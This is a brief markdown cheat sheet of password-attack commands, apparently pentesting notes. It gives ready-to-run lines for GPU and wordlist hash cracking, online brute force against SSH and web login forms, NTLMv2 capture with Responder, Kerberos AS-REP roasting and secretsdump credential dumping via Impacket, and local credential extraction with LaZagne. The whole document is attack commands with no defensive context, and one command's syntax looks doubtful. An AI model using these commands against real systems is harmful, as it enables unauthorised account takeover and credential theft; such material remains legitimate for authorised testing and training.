# 🔑 Password Attacks

Offline cracking, online brute force, wordlist generation, hash extraction.

### 1. Hashcat — GPU offline cracking
```bash
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 22000 handshake.hc22000 -a 3 ?d?d?d?d?d?d?d?d
hashcat -m 13100 kerberoast.txt rockyou.txt --force
```

### 2. John the Ripper
```bash
john --format=raw-md5 --wordlist=rockyou.txt hashes.txt
john --show hashes.txt
```

### 3. Hydra — online brute force
```bash
hydra -L users.txt -P pass.txt ssh://10.10.10.5
hydra -l admin -P rockyou.txt http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"
```

### 4. Medusa
```bash
medusa -h 10.10.10.5 -u admin -P rockyou.txt -M ssh
```

### 5. Ncrack
```bash
ncrack -p 22 --user root -P pass.txt 10.10.10.5
```

### 6. Crunch / CeWL — wordlist generator
```bash
crunch 8 12 abc123 -o wordlist.txt
cewl https://target.com -d 3 -m 6 -w words.txt
```

### 7. Responder — NTLMv2 capture (network)
```bash
responder -I eth0 -wrf
```

### 8. Impacket (secretsdump, GetNPUsers)
```bash
impacket-GetNPUsers DOMAIN/ -dc-ip 10.10.10.5 -usersfile users.txt -no-pass
impacket-secretsdump DOMAIN/admin:pass@10.10.10.5
```

### 9. LaZagne — extract local credentials
```bash
lazagne all
```

### 10. PACK / rulesfinder — rule-based cracking
```bash
pack -s target.hash wordlist.txt
```
